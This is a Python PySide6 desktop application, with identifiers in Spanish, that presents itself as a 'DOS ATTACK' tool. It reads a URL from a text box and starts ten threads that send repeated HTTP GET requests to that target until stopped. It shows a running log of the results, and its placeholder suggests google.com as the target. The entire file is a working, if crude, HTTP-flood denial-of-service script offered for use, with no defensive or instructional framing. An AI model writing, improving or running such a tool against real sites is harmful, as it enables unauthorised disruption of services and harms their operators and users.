import sys
import requests
import threading
import time
from PySide6.QtWidgets import QApplication, QLabel, QLineEdit, QPushButton, QWidget, QTextEdit
from PySide6.QtCore import QObject, Signal, Slot


class Comunicador(QObject):
 log_signal = Signal(str)


comunicador = Comunicador()
atacando = False
historial_lineas = []


def realizar_peticiones(url):
 global atacando
 while atacando:
  try:
   response = requests.get(url, timeout=3)
   msg = f"[+] Enviado -> Status: {response.status_code}"
  except Exception:
   msg = f"[-] Error en conexión"
  comunicador.log_signal.emit(msg)


def gestionar_ataque():
 global atacando
 target = link.text()

 if not target.startswith("http"):
  results.append("(!) Escriba un link valido...")
  return

 if not atacando:
  atacando = True
  btn_attack.setText("STOP")
  btn_attack.setStyleSheet("background: #292828; color: white;")
  results.append(f"<b>[*] Atacando: {target}</b>")

  for _ in range(10):
   threading.Thread(target=realizar_peticiones,
                    args=(target,), daemon=True).start()
 else:
  atacando = False
  btn_attack.setText("START")
  btn_attack.setStyleSheet("background: #D60011; color: white;")
  results.append("[!] Detenido.")


@Slot(str)
def agregar_resultado(texto):
 global historial_lineas
 historial_lineas.append(texto)

 if len(historial_lineas) > 15:
  historial_lineas.pop(0)

 results.setHtml("<br>".join(historial_lineas))
 results.verticalScrollBar().setValue(results.verticalScrollBar().maximum())


app = QApplication(sys.argv)
comunicador.log_signal.connect(agregar_resultado)

app.setStyleSheet("""
#window{ background:#91010C; color:#fff; }
#link{ border-radius:4px; border:1px solid #999; color: #000; padding-left: 5px;}
#btn_attack{ background:#D60011; border-radius:4px; color:white; border:1px solid #999; font-weight:bold; }
#results{ border:1px solid #999; border-radius:4px; color:#fff; background: #BF000F; font-family: 'Consolas'; font-size: 11px; }
""")

window = QWidget()
window.setObjectName("window")
window.setWindowTitle("DOS ATTACK")
window.resize(400, 300)

link = QLineEdit(window)
link.setPlaceholderText("https://www.google.com")
link.setGeometry(30, 50, 200, 40)
link.setObjectName("link")

btn_attack = QPushButton("START", window)
btn_attack.setGeometry(250, 50, 100, 40)
btn_attack.setObjectName("btn_attack")
btn_attack.clicked.connect(gestionar_ataque)

etiqueta_info_resultado = QLabel("Result Of The Attack", window)
etiqueta_info_resultado.setGeometry(115, 110, 250, 40)
etiqueta_info_resultado.setStyleSheet("""
font-weight:bold;
font-size:16px;
color:#fff;
 """)

results = QTextEdit(window)
results.setReadOnly(True)
results.setGeometry(5, 150, 390, 140)
results.setObjectName("results")

window.show()
sys.exit(app.exec())
